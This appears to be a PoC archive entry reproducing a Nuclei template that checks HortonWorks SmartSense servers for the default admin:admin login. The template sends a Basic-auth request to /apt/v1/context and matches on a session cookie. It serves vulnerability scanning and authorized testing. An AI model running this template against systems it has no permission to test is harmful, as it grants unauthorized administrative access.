---
title: 'smartsense-default-login: HortonWorks SmartSense Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: HortonWorks SmartSense
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/hortonworks/smartsense-default-login.yaml
biupoc_url: https://poc.biu.life/ti/-4LHRJ8CFkayO8KLkZL2BNSSGN4VjI_lEQXX0E7BFSwtyX9lzLlwxHvnElfWm6vpn3F3AKEROUHU-QvRtCo8PXjGPX5v5S9a0LuCXQ
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/1817
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/hortonworks/hortonworks-smartsense-default-credentials.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://community.cloudera.com/t5/Archives-of-Support-Questions/Ambari-Blueprint-doesn-t-configure-the-SmartSense/m-p/173471
- https://help.smartsense.co/hc/en-us/articles/15576800439956-Web-App-Logging-In
- https://www.davidmcginnis.net/post/debugging-from-the-field-smartsense-activity-explorer-stops-working
---

# smartsense-default-login: HortonWorks SmartSense Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-4LHRJ8CFkayO8KLkZL2BNSSGN4VjI_lEQXX0E7BFSwtyX9lzLlwxHvnElfWm6vpn3F3AKEROUHU-QvRtCo8PXjGPX5v5S9a0LuCXQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：HortonWorks SmartSense
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HortonWorks SmartSense default admin login information was detected.

## PoC

```yaml
id: smartsense-default-login

info:
  name: HortonWorks SmartSense Default Login
  author: Techryptic (@Tech)
  severity: high
  description: HortonWorks SmartSense default admin login information was detected.
  reference:
    - https://docs.cloudera.com/HDPDocuments/SS1/SmartSense-1.2.2/bk_smartsense_admin/content/manual_server_login.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: hortonworks,smartsense,default-login,vuln

http:
  - raw:
      - |
        GET /apt/v1/context HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    payloads:
      username:
        - admin
      password:
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "Set-Cookie: SUPPORTSESSIONID"
        part: header

      - type: word
        words:
          - "smartsenseId"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100d04a6dcf649ec9cb7d499ad8d3a8de93b7b655e1cceb1e1d7e339c0d8d11edc9022100f5ef95c7b3b736f9d2f5deb3e91d484b00edc6f7ccce1215a2e30d46157e2664:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_smartsense-default-login-hortonworks-smartsense-default-login.yaml`](../../pocs/2025/2025_smartsense-default-login-hortonworks-smartsense-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/hortonworks/smartsense-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/1817
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/hortonworks/hortonworks-smartsense-default-credentials.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://community.cloudera.com/t5/Archives-of-Support-Questions/Ambari-Blueprint-doesn-t-configure-the-SmartSense/m-p/173471
- https://help.smartsense.co/hc/en-us/articles/15576800439956-Web-App-Logging-In
- https://www.davidmcginnis.net/post/debugging-from-the-field-smartsense-activity-explorer-stops-working
